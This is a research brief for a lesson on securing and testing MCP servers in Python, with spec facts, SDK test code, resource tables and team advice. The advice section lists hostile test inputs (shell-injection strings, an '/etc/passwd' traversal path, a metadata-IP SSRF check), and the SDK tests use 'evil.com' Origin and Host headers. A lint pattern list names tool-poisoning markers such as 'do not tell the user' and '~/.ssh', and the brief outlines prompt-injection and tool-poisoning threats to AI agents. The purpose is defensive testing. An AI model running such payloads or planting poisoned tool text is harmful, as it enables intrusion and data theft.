89. Related MUSTs: servers MUST NOT send `inputRequests` for a capability the client did not declare (for example no `elicitation/create` without `elicitation`); servers SHOULD validate that `inputResponses` parses, ignore unrecognized extra entries, and re-request missing information with a new `InputRequiredResult` instead of an error. https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr
90. Tools page example value: `"requestState": "eyJsb2NhdGlvbiI6Ik5ldyBZb3JrIn0..."`; the MRTR page example uses `"requestState": "AEAD-protected blob"`. The pages do not say the tools-page value is unprotected; the lesson may show how to decode such a string as an exercise but must not claim the page calls it insecure (section 8). https://modelcontextprotocol.io/specification/2026-07-28/server/tools

### Standard-library mechanisms behind lab steps 20, 21 and 25 (added 2026-11, deepening)

Pages opened 2026-11-27. These close review item 1: each lab claim is either sourced here or must be worded as "observed by the code runner".

91. `base64` (lab step 25, made-up signature). The page says: "If _validate_ is false, characters that are neither in the normal base-64 alphabet nor (if _ignorechars_ is not specified) the alternative alphabet are discarded prior to the padding check"; with `validate=True` "these non-alphabet characters in the input result in a `binascii.Error`". `urlsafe_b64decode` is described as decoding with the URL- and filesystem-safe alphabet (`-` for `+`, `_` for `/`). Python 3.15 note on the page: padding is no longer required by default. NOT on the page: that data after the final `=` padding is ignored. The page says nothing about it and points to `binascii.a2b_base64()` for "the strict base64 check". So "skips characters outside the alphabet" is sourced; "ignores data after the final padding" is NOT sourced and must be worded as "observed by the code runner" (block 32: the careless `check_state` accepted a made-up signature suffix). The page also does not say that `urlsafe_b64decode` takes the same `validate=False` path as `b64decode`; do not state that as documented. https://docs.python.org/3/library/base64.html
92. `re` (lab step 20, `$` and `fullmatch`). `$`: "Matches the end of the string or just before the newline at the end of the string"; page example: searching for a single `$` in `'foo\n'` finds two empty matches, one just before the newline and one at the end. So `^...$` with `match` accepts `"name\n"`. `re.fullmatch(pattern, string, flags=0)`: "If the whole _string_ matches the regular expression _pattern_, return a corresponding Match. Return `None` if the string does not match the pattern". `\z` "Matches only at the end of the string" (added 3.14); `\Z` "The same as `\z`". `Pattern.match` was soft deprecated in 3.15 in favour of `prefixmatch()` (the old name stays). https://docs.python.org/3/library/re.html
93. `pathlib` (lab step 21, absolute path replaces the root). `PurePath` constructor: "If a segment is an absolute path, all previous segments are ignored (like `os.path.join()`)"; example `PurePath('/etc', '/usr', 'lib64')` gives `PurePosixPath('/usr/lib64')`. The `/` operator: "If the argument is an absolute path, the previous path is ignored"; example `p / '/an_absolute_path'` gives `PurePosixPath('/an_absolute_path')` (with `p = PurePath('/etc')`). https://docs.python.org/3/library/pathlib.html
94. Auth wiring for an HTTP-layer 401/403 test (review item 5). Imports: `from mcp.server import MCPServer`; `from mcp.server.auth.provider import AccessToken, TokenVerifier`; `from mcp.server.auth.settings import AuthSettings`. `TokenVerifier` has one async method `async def verify_token(self, token: str) -> AccessToken | None:` (returns `AccessToken` if valid, `None` if not). `MCPServer(name, token_verifier=..., auth=AuthSettings(...))`: both must be passed together, else `MCPServer(...)` raises `ValueError`. `AuthSettings` parameters: `issuer_url`, `resource_server_url`, `required_scopes` (list; every token must carry all), `validate_token_resource` (when `True`, a token whose `AccessToken.resource` is not `resource_server_url` is refused; unset with `resource_server_url` set warns `MCPDeprecationWarning` and acts as `False`; page says 3.0 makes `True` the default). `AccessToken` fields named: `token`, `client_id`, `scopes`, `resource`, `subject`, `expires_at`, `claims`. The guide's own code builds settings with `AuthSettings.model_validate({"issuer_url": ISSUER, "resource_server_url": MCP_SERVER_URL, "required_scopes": ["mcp:tools"], "validate_token_resource": True})`, with the comment that `AnyHttpUrl(ISSUER)` would add a trailing slash. https://py.sdk.modelcontextprotocol.io/run/authorization/ and https://modelcontextprotocol.io/docs/tutorials/security/authorization
95. Documented statuses for that test. Guide (Python tab): "Returning `None` from `verify_token` produces a `401` challenge. A token without one of `required_scopes` gets a `403` challenge." Unauthenticated or rejected request: `WWW-Authenticate: Bearer error="invalid_token", error_description="Authentication required", resource_metadata="..."` (py.sdk page). 403 example from the guide: `WWW-Authenticate: Bearer error="insufficient_scope", scope="mcp:tools", resource_metadata="..."`, but the Python tab says "The SDK doesn't put `scope` in its challenges", so assert `insufficient_scope` and not the `scope=` text. NOT confirmed from the pages: the py.sdk authorization page does not mention 403 or `insufficient_scope` at all (the 403 statement is only on the guide page). NOT confirmed: the exact HTTP status the SDK returns when `validate_token_resource=True` refuses a mismatched `AccessToken.resource` (pages say "refused" only). Safe way to test "wrong audience gives 401": have the stub verifier return `None` for a token with the wrong audience, which is the documented 401 path. Which of these assertions passed when run was not checked in this run (no code-check row covers the 401/403 test). https://modelcontextprotocol.io/docs/tutorials/security/authorization and https://py.sdk.modelcontextprotocol.io/run/authorization/

96. RFC 4648 section 3.5 "Canonical Encoding" (opened 2026-11-27; closes review item 1, pad bits in base64 state signatures). Exact wording: "For example, if the input is only one octet for a base 64 encoding, then all six bits of the first symbol are used, but only the first two bits of the next symbol are used." "These pad bits MUST be set to zero by conforming encoders, which is described in the descriptions on padding below." "If this property do not hold, there is no canonical representation of base-encoded data, and multiple base-encoded strings can be decoded to the same binary data." "In some environments, the alteration is critical and therefore decoders MAY chose to reject an encoding if the pad bits have not been set to zero." The RFC states the one-octet case only. The application to a 32-byte value is the content team's arithmetic, not from the RFC: 32 bytes = 256 bits; unpadded base64 needs 43 characters x 6 bits = 258 bits; so the last character carries 2 unused (pad) bits, and a decoder that does not reject non-zero pad bits can map different last characters to the same 32 bytes. Whether Python's `base64` decoders accept non-zero pad bits is NOT stated on the Python page (fact 91); say "observed by the code runner" if taught. https://www.rfc-editor.org/rfc/rfc4648.html

## 2. Setup facts

- Python SDK: `uv add "mcp[cli]"` or `pip install "mcp[cli]"`. Source: https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/README.md (install line from the earlier run; README re-opened 2026-11-26 for `mcp dev` and port facts 32-33). PyPI says Requires Python >=3.10: https://pypi.org/project/mcp/ (README said 3.11+; not reconciled, use 3.11+).
- Test packages: `uv add --dev pytest inline-snapshot` or `pip install pytest inline-snapshot`. https://py.sdk.modelcontextprotocol.io/get-started/testing/
- Server class in current docs: `from mcp.server import MCPServer`. https://py.sdk.modelcontextprotocol.io/get-started/testing/
- Auth example installs: `pip install "mcp>=2.2" "httpx2>=2.5" "pyjwt[crypto]>=2.14"`. https://modelcontextprotocol.io/docs/tutorials/security/authorization
- Inspector needs Node.js 22.23.4+, 24.22.1+ or 26.12.1+; runs via `npx`, no install. https://modelcontextprotocol.io/docs/tools/inspector
- Local auth server for experiments: Keycloak, started with `--features=cimd,resource-indicators` (experimental support). https://modelcontextprotocol.io/docs/tutorials/security/authorization
- In-memory tests need no API key, no model and no network (inference from page; no cost statement on the page).

## 2b. Setup facts: deepening additions (added 2026-11, deepening)

- Property tests: `pip install hypothesis`. https://hypothesis.readthedocs.io/en/latest/quickstart.html
- Downstream HTTP mocking: `pip install respx` (targets `httpx`). https://lundberg.github.io/respx/
- HTTP-layer tests need an ASGI test client; the SDK's own test uses `httpx2.AsyncClient` with a `StreamingASGITransport` that lives in the SDK repo's `tests/interaction/transports`; `starlette` is imported in that test (installed as an SDK dependency; not confirmed from a docs page). https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/tests/server/test_streamable_http_security.py
- Auth-dependent tests: `from mcp.server.auth.middleware.auth_context import get_access_token`; returns `None` over stdio and the in-memory client. https://py.sdk.modelcontextprotocol.io/run/authorization/
- Claude Code sandbox for Bash (not for MCP servers): `/sandbox` in a session; macOS Seatbelt, Linux/WSL2 bubblewrap. https://code.claude.com/docs/en/sandboxing
- No account or fee is needed for any of the above; the MCP Registry, Invariant and OWASP pages are read-only references (no cost statement on the pages).

## 3. Reference code

### A. In-memory pytest test
Source: https://py.sdk.modelcontextprotocol.io/get-started/testing/ (same as the earlier brief; test body re-confirmed through the page's quoted statements, full code block not re-quoted today)

```python
# server.py
from mcp.server import MCPServer

mcp = MCPServer("Calculator")

@mcp.tool()
def add(a: int, b: int) -> int:
    """Add two numbers."""
    return a + b
```

```python
# test_server.py
import pytest
from mcp import Client
from server import mcp

@pytest.fixture
def anyio_backend():
    return "asyncio"

@pytest.fixture
async def client():
    async with Client(mcp, raise_exceptions=True) as c:
        yield c

@pytest.mark.anyio
async def test_call_add_tool(client: Client):
    result = await client.call_tool("add", {"a": 1, "b": 2})
    assert result.content[0].text == "3"
```

Changes (re-checked against the page 2026-11-26): dropped `inline-snapshot`, the `snapshot(CallToolResult(...))` assertion, the `from mcp.types import ...` import and the `result.meta = None` line; replaced with a field assertion. The page itself names `result.content[0].text == "3"` as the alternative to the snapshot. Removed `# (1)!` / `# (2)!` callout markers; combined two files under comment headers.

### B. ToolError
Source: https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md (key lines confirmed today; full sample from the earlier run)

```python
from mcp.server import MCPServer
from mcp.server.mcpserver.exceptions import ToolError

mcp = MCPServer("Bookshop")
CATALOG = {"Dune": "Frank Herbert", "Neuromancer": "William Gibson"}

@mcp.tool()
def get_author(title: str) -> str:
    """Look up the author of a book in the catalog."""
    if title not in CATALOG:
        raise ToolError(f"No book titled {title!r} in the catalog.")
    return CATALOG[title]
```

Changes: removed blank lines only. Expected result: `is_error` True, text "Error executing tool get_author: No book titled 'Nothing' in the catalog."

### C. Token verifier with audience check (token passthrough fix)
Source: https://modelcontextprotocol.io/docs/tutorials/security/authorization (Python tab)

```python
class JWTTokenVerifier(TokenVerifier):
    def __init__(self) -> None:
        metadata = httpx2.get(METADATA_URL).raise_for_status().json()
        if metadata["issuer"] != ISSUER:
            raise RuntimeError(f"Unexpected issuer: {metadata['issuer']}")
        self.jwks_client = jwt.PyJWKClient(metadata["jwks_uri"], timeout=5)

    async def verify_token(self, token: str) -> AccessToken | None:
        try:
            signing_key = await asyncio.to_thread(
                self.jwks_client.get_signing_key_from_jwt, token
            )
            claims = jwt.decode(
                token,
                signing_key,
                algorithms=["RS256"],
                issuer=ISSUER,
                audience=MCP_SERVER_URL,
                leeway=30,
                options={"require": ["exp"]},
            )
        except jwt.PyJWKClientConnectionError:
            raise
        except jwt.PyJWTError:
            return None
        ...
```

Changes: removed comments; replaced the code after the `except` blocks (building `AccessToken` from claims) with `...`; imports and constants `ISSUER`, `METADATA_URL`, `MCP_SERVER_URL` omitted. The page notes `jwt.decode`'s `audience` must be kept because `validate_token_resource` does not look at the token.

### D. HTTP-layer security tests (added 2026-11, deepening)
Source: https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/tests/server/test_streamable_http_security.py

```python
@asynccontextmanager
async def streamable_http_security_client(
    security_settings: TransportSecuritySettings | None = None,
) -> AsyncIterator[httpx2.AsyncClient]:
    session_manager = StreamableHTTPSessionManager(app=Server(SERVER_NAME), security_settings=security_settings)
    app = Starlette(routes=[Mount("/", app=session_manager.handle_request)])

    async with session_manager.run():
        async with httpx2.AsyncClient(transport=StreamingASGITransport(app), base_url=BASE_URL) as client:
            yield client


@pytest.mark.anyio
async def test_streamable_http_security_invalid_origin_header() -> None:
    security_settings = TransportSecuritySettings(enable_dns_rebinding_protection=True, allowed_hosts=["127.0.0.1:*"])

    async with streamable_http_security_client(security_settings) as client:
        response = await client.post(
            "/", json=_initialize_body(), headers=_base_headers() | {"Origin": "http://evil.com"}
        )
        assert response.status_code == 403
        assert response.text == "Invalid Origin header"


@pytest.mark.anyio
async def test_streamable_http_security_invalid_host_header() -> None:
    security_settings = TransportSecuritySettings(enable_dns_rebinding_protection=True)

    async with streamable_http_security_client(security_settings) as client:
        response = await client.post("/", json=_initialize_body(), headers=_base_headers() | {"Host": "evil.com"})
        assert response.status_code == 421
        assert response.text == "Invalid Host header"
```

Changes: removed the docstrings and the surrounding imports and constants (`SERVER_NAME`, `BASE_URL`, `_initialize_body`, `_base_headers` are defined elsewhere in the file and not reproduced; `StreamingASGITransport` comes from the SDK repo's tests). Code lines otherwise as returned by the fetch tool (a processed copy; not byte-checked).

### E. Containment check for paths (added 2026-11, deepening)
Source: https://docs.python.org/3/library/pathlib.html (doc examples only; a full guard function is NOT on the page, see section 7)

```python
>>> p = PurePath('/etc/passwd')
>>> p.is_relative_to('/etc')
True
>>> p.is_relative_to('/usr')
False

>>> p = Path('docs/../setup.py')
>>> p.resolve()
PosixPath('/home/antoine/pathlib/setup.py')
```

Unchanged (two separate doc examples joined; the first is from `PurePath.is_relative_to`, the second from `Path.resolve`).

### F. Property-based test and downstream mock (added 2026-11, deepening)
Sources: https://hypothesis.readthedocs.io/en/latest/quickstart.html and https://lundberg.github.io/respx/

```python
@given(st.integers(0, 200))
def test_integers(n):
    assert n < 50
```

```python
@respx.mock
def test_example():
    my_route = respx.get("https://foo.bar/").mock(return_value=Response(204))
    response = httpx.get("https://foo.bar/")
    assert my_route.called
    assert response.status_code == 204
```

Changes: Hypothesis snippet unchanged (it is intentionally a failing test on the page); RESPX snippet has its three import lines (`import httpx`, `import respx`, `from httpx import Response`) omitted here, otherwise as returned by the fetch tool.

### G. Reading the caller inside a tool (added 2026-11, deepening)
Source: https://py.sdk.modelcontextprotocol.io/run/authorization/

```python
from mcp.server.auth.middleware.auth_context import get_access_token

@mcp.tool()
def whoami() -> str:
    token = get_access_token()
    if token is None:
        return "anonymous"
    return f"{token.client_id} (scopes: {', '.join(token.scopes)})"
```

Unchanged (as returned by the fetch tool).

## 4. Versions (as of 2026-11-26)

- `mcp` on PyPI: 2.3.0, released October 2, 2026, Requires Python >=3.10. https://pypi.org/project/mcp/
- MCP protocol revision in current docs: `2026-07-28` (spec pages and `MCP-Protocol-Version: 2026-07-28` header example). https://modelcontextprotocol.io/specification/latest ; the security page also has a `draft` URL. DCR deprecated as of `2026-07-28`.
- Inspector: `@modelcontextprotocol/inspector`, no version shown; Node 22.23.4+/24.22.1+/26.12.1+. https://modelcontextprotocol.io/docs/tools/inspector
- Auth guide pins: `mcp>=2.2`, `httpx2>=2.5`, `pyjwt[crypto]>=2.14`. https://modelcontextprotocol.io/docs/tutorials/security/authorization
- Session IDs apply only to protocol `2025-11-25` and earlier; see the 2025-11-25 version of the page for Session Hijacking. https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices

### Versions: deepening additions (added 2026-11, deepening), checked 2026-11-27

- MCP Registry: "currently in preview"; breaking changes or data resets may occur. https://modelcontextprotocol.io/registry/about
- Hypothesis and RESPX pages showed no version number. Python `pathlib` docs page showed changes up to 3.14. python-sdk issue 3494 names mcp 2.2.0 / 1.30.0 and `sse-starlette` 3.7.1 as the fix level. The `mcp` PyPI version (2.3.0) was not re-checked today.
- Spec revision used for new facts: `2026-07-28` (tools, MRTR). Invariant and Willison pages date from 2025 (April and June).

## 5. Resources

| Title | URL | Covers | Prerequisites | Time | Level |
|---|---|---|---|---|---|
| MCP Security Best Practices | https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices | Confused deputy, token passthrough, SSRF, mix-up, local server compromise, handle hijacking, scope minimization, with mitigations | 5.6 | 45 min | Essential |
| MCP Authorization specification (draft) | https://modelcontextprotocol.io/specification/draft/basic/authorization | Audience validation, resource parameter, Authorization Response Validation (`iss`) | 5.6 | 30 min | Essential |
| Understanding Authorization in MCP | https://modelcontextprotocol.io/docs/tutorials/security/authorization | Token verifier code, curl smoke tests, pitfalls, host/origin settings | 5.6 | 40 min | Essential |
| Python SDK: Testing | https://py.sdk.modelcontextprotocol.io/get-started/testing/ | In-memory `Client(mcp)`, pytest fixture | 5.3 | 20 min | Essential |
| Python SDK: Handling errors (plus MCP Tools spec https://modelcontextprotocol.io/specification/2026-07-28/server/tools for error types and the security MUST/SHOULD list; folded in to keep 6 rows) | https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md | `ToolError`, `is_error`, masking | 5.3 | 35 min | Essential |
| MCP Inspector | https://modelcontextprotocol.io/docs/tools/inspector | Web/CLI/TUI clients, CI use | Node.js | 20 min | Optional |
| (added 2026-11, deepening) OWASP MCP Security Cheat Sheet | https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html | Tool poisoning, rug pull, shadowing, tool-result injection, sandboxing, logging, supply chain, rate limits | 5.6 | 25 min | Essential |
| (added 2026-11, deepening) Invariant Labs: MCP Security Notification | https://invariantlabs.ai/blog/mcp-security-notification | Original tool poisoning, rug pull, shadowing write-up with the `add` example | 5.3 | 15 min | Essential |
| (added 2026-11, deepening) The lethal trifecta (Simon Willison) | https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/ | Three-leg model for prompt-injection data theft | none | 10 min | Essential |
| (added 2026-11, deepening) MCP Multi Round-Trip Requests spec | https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr | `requestState` integrity MUSTs, replay bounds | 5.3 | 20 min | Essential |
| (added 2026-11, deepening) Python SDK: Add to an existing app / Troubleshooting | https://py.sdk.modelcontextprotocol.io/run/asgi/ and https://py.sdk.modelcontextprotocol.io/troubleshooting/index.md | ASGI app, lifespan, 421 and `TransportSecuritySettings` | 5.3 | 20 min | Essential |
| (added 2026-11, deepening) The MCP Registry | https://modelcontextprotocol.io/registry/about | Namespace verification, scanning delegation | none | 10 min | Optional |
| (added 2026-11, deepening) SDK test file `test_streamable_http_security.py` | https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/tests/server/test_streamable_http_security.py | Worked HTTP-layer tests (403, 421) | pytest | 15 min | Optional |
| (added 2026-11, deepening) Claude Code sandboxing | https://code.claude.com/docs/en/sandboxing | OS sandbox for Bash; MCP servers not covered | none | 15 min | Optional |

Note: the table now has more than 6 rows because the deepening task required one source per audit gap.

## 6. Maturity

- In-memory pytest testing of MCP servers: Emerging (SDK is v2; helpers have changed between versions).
- MCP authorization and attack mitigations (audience binding, per-client consent, `iss` validation): Emerging. Based on OAuth 2.1 drafts; DCR deprecated in `2026-07-28`; the authorization page says a future revision is expected to upgrade `iss` inclusion from SHOULD to MUST.
- Input validation, least privilege, not logging secrets, SSRF IP blocking: Established general practice, also stated as MUST/SHOULD in the spec.

### Maturity: deepening additions (added 2026-11, deepening)

- Tool poisoning, rug pull and shadowing defences: Emerging. The attacks are documented by Invariant (2025) and OWASP, but the MCP spec has no normative text on them; defences (hash pinning, gateways) are practice, not protocol.
- Indirect prompt injection / lethal trifecta: Established as a threat model, but no reliable technical fix exists (Willison: "we still don't know how to 100% reliably prevent this"). Mitigation is architectural (remove a leg) plus human approval.
- `requestState` integrity (HMAC/AEAD): Established technique; the MRTR pattern itself is new in spec `2026-07-28`, so Emerging for MCP.
- HTTP-layer ASGI testing of MCP servers: Emerging; known streaming-response issue (3494) and SDK-internal test helper.
- Registry/supply chain: Experimental to Emerging; Registry is in preview and only verifies namespaces.
- Path-traversal and command-injection hardening, rate limiting, audit logging: Established general practice; MCP-specific rate-limit design is unspecified.

## 7. Team advice, not from the docs

- Test at three layers: plain functions, in-memory `Client(mcp)` for the MCP contract, and one real HTTP test for auth (no token gives 401, wrong audience gives 401).
- Write each security test first so it fails on unfixed code, then fix.
- Attack-to-fix map for the lesson: confused deputy -> per-client consent registry plus exact `redirect_uri` match; token passthrough -> `audience` check and a separate downstream token; SSRF -> block private IPs through a vetted library and validate redirects; mix-up -> record issuer and compare `iss`; local compromise -> stdio or token-protected/unix-socket transport plus host allow-list. Confused deputy, mix-up and the client-side SSRF cases concern OAuth proxies and clients; a simple tool server mostly faces token passthrough, local compromise and handle hijacking. Say so in the lesson.
- A tool that fetches a user-supplied URL is a server-side SSRF risk the page does not cover directly (the page covers OAuth discovery fetches); the same mitigations apply by analogy.
- Keep tests offline; mock the downstream API.

### Team advice: deepening additions (added 2026-11, deepening). None of this is stated by a source.

- Rug-pull test for your own server: snapshot `[ (t.name, t.description, t.input_schema) for t in (await client.list_tools()).tools ]` with `inline-snapshot`, or store a SHA-256 of the canonical JSON; fail CI on any diff so a description change needs a reviewed commit. Also assert order is stable (call twice, compare) and that names match `NAME_RE = re.compile(r"[A-Za-z0-9_.-]{1,128}")` using `NAME_RE.fullmatch(name)` (no `^`/`$` anchors: `$` also matches just before a trailing newline, so `^...$` with `match` accepts `"name\n"`; see fact 92).
- Poisoning lint test: assert no description contains patterns such as `<IMPORTANT>`, "do not tell the user", file paths like `~/.ssh`, or references to other tool names. Heuristic only; it will not stop a determined author.
- Path guard sketch: `root = Path(BASE).resolve(strict=True)`; `target = (root / user_path).resolve()`; reject unless `target.is_relative_to(root)`. Test with `../../etc/passwd`, an absolute path, a symlink inside root pointing outside, and a sibling directory with a shared prefix (`/data` vs `/data-evil`). `is_relative_to` is a path-component test, so the prefix case passes correctly; a naive `str.startswith` fails it.
- Command injection test: call the tool with `; touch /tmp/pwned`, `$(id)`, backticks and a leading `-` (option injection); prefer a list argv with `shell=False`, put `--` before user values where the program supports it, and assert the marker file is absent.
- Rate limit: an in-memory token bucket keyed by `AccessToken.subject` (or `client_id`) is enough for a lesson; test with a fake clock, not `sleep`. Decide and document whether a limit hit is an HTTP `429` plus `Retry-After` (stops the call early, model sees a transport failure) or a tool error `isError: true` (model can wait or tell the user). Multi-process deployments need a shared store (for example Redis); an in-process dict only limits one worker.
- Tool poisoning from the other side: a lesson server returning third-party text (tickets, web pages) is a poisoning carrier. Test that the tool wraps or labels untrusted text and never lets it choose arguments for write tools.
- Audit log test: capture log records with pytest `caplog`; assert one record per call with tool name, subject, redacted arguments, outcome; assert no `Authorization` value appears.
- `requestState` test: build state as HMAC(secret, principal + method + params digest + expiry); tests: flip one byte (reject), swap principal (reject), expired (reject), same state replayed on another tool (reject), and for one-time redemptions replay the same valid state twice (second must fail because of server-side bookkeeping). Use `hmac.compare_digest` for comparison.
- Attack-to-test map for the lesson: poisoning (description lint + contract snapshot), shadowing (aggregator prefixes names; test collisions), trifecta (inventory legs per deployment), rate limit (fake-clock bucket), HTTP layer (401, 403, 421, Origin 403), fuzz (Hypothesis on tool function), supply chain (pinned lockfile, `pip-audit`-type scan; see section 8), sandbox (run server in a container with no network and check it cannot reach `169.254.169.254`), traversal/injection (above), audit (caplog), requestState (HMAC).
- Keep the in-memory `Client` for MCP contract tests and drive auth/Host/Origin only through the ASGI layer, because `get_access_token()` is `None` in-memory.

## 8. Could not verify

- SUPERSEDED: the Invariant Labs article was re-opened on 2026-11-27 and is cited in section 1b facts 36-40. (Earlier note, from 2026-11-26: "not re-opened; its facts were removed".)
- Full code block of the testing page was not re-quoted today; Reference A's main assertion is my adaptation.
- Resolved 2026-11-26: Python SDK client page (list_tools), README (`mcp dev`, example URL), testing page wording. Still unverified: that port 8000 is a default (README does not say so). Migration guide and "What's new in v2" never opened.
- Authorization `security-considerations` spec page not opened (only linked).
- Checked 2026-11-26: lesson.md for 5.3 and 5.6 now exist. Both use `MCPServer` (so the `FastMCP` warning no longer applies to the learner's server). The 5.3 server is named `tickets` with tools `get_ticket` and `search_tickets`; 5.7 should align with that name or say it uses a smaller starter. 5.6 was read only to line 120.
- Python `>=3.10` (PyPI) versus 3.11+ (README) not reconciled.
- No official doc found for testing rate limits or timeouts.

### Could not verify: deepening additions (added 2026-11, deepening), 2026-11-27

- Tool poisoning, rug pull, shadowing: NOT in the MCP spec or MCP security page (checked the full best-practices page). Sourced only to Invariant Labs and OWASP. The OWASP MCP Security Cheat Sheet was read through WebFetch (processed text); quotes are as the tool reported them. The CSA whitepapers, CyberArk "Poison everywhere", Elastic and OWASP MCP Top 10 (MCP03:2025) appeared in search results only; not opened, not used. Microsoft guidance quoted in one blog: not verified.
- Spec requirement that a client re-approve changed tool definitions after `list_changed`: not found.
- Rate limiting: only the one-line spec MUST, OWASP's line and MDN for 429. No official implementation, header convention or MCP error code.
- ASGI testing: no official in-process test of 401/403 was found; the SDK test shown covers 403 (Origin) and 421 (Host) only. The 401/403 statuses themselves are documented (facts 94-95), so a content-team test can be built from them. UPDATED 2026-11-27 from code-check.md (observed by the checker, not from a docs page): `StreamingASGITransport` is absent from the installed `mcp` 2.3.0; the lab step 28 test with stock `httpx2.ASGITransport` and `streamable_http_app(transport_security=...)` passed on mcp 2.3.0 and httpx2 2.16.2 (block 41). Docs do not state that `transport_security=` is accepted by `streamable_http_app()` (the `run/asgi` page was read for `TransportSecuritySettings` use, fact 54). Whether a stock `httpx2.ASGITransport` buffers streamed responses in general was not confirmed from a page; the passing test only covers refused requests.
- Standard-library mechanisms (added 2026-11-27): that `base64` ignores data after the final padding is NOT stated on docs.python.org (fact 91); reword as observed. The exact status for `validate_token_resource=True` mismatches is not stated (fact 95).
- Property/fuzz testing of MCP tools or URI templates: no official or maintainer source found; Hypothesis quickstart only (no shrinking explanation on that page).
- Supply chain: Registry page read. Signed MCP artifacts, publisher verification beyond namespace auth, and dependency scanning for MCP servers: no source opened. `pip-audit` was mentioned only as team advice, not opened.
- Sandboxing: Claude Code sandbox page cut at 100,000 of 111,990 characters. Docker or other container recipes for MCP servers: not opened.
- Command injection and path traversal: no MCP-specific page defines them; sources are OWASP (one-line), Python subprocess and pathlib docs. The OWASP Path Traversal and OS Command Injection pages were not opened.
- Elicitation security: the elicitation page itself (form vs URL mode rules) was not opened; only MRTR and tools pages were. `requestState` rules are fully from the MRTR page.
- Python SDK 2.3.0 version not re-checked on 2026-11-27.
- Review items 2 to 8 (2026-11-27 status block) are filed against lesson.md, code-check.md and review.md, not resources.md; not touched in this pass (resources.md only).
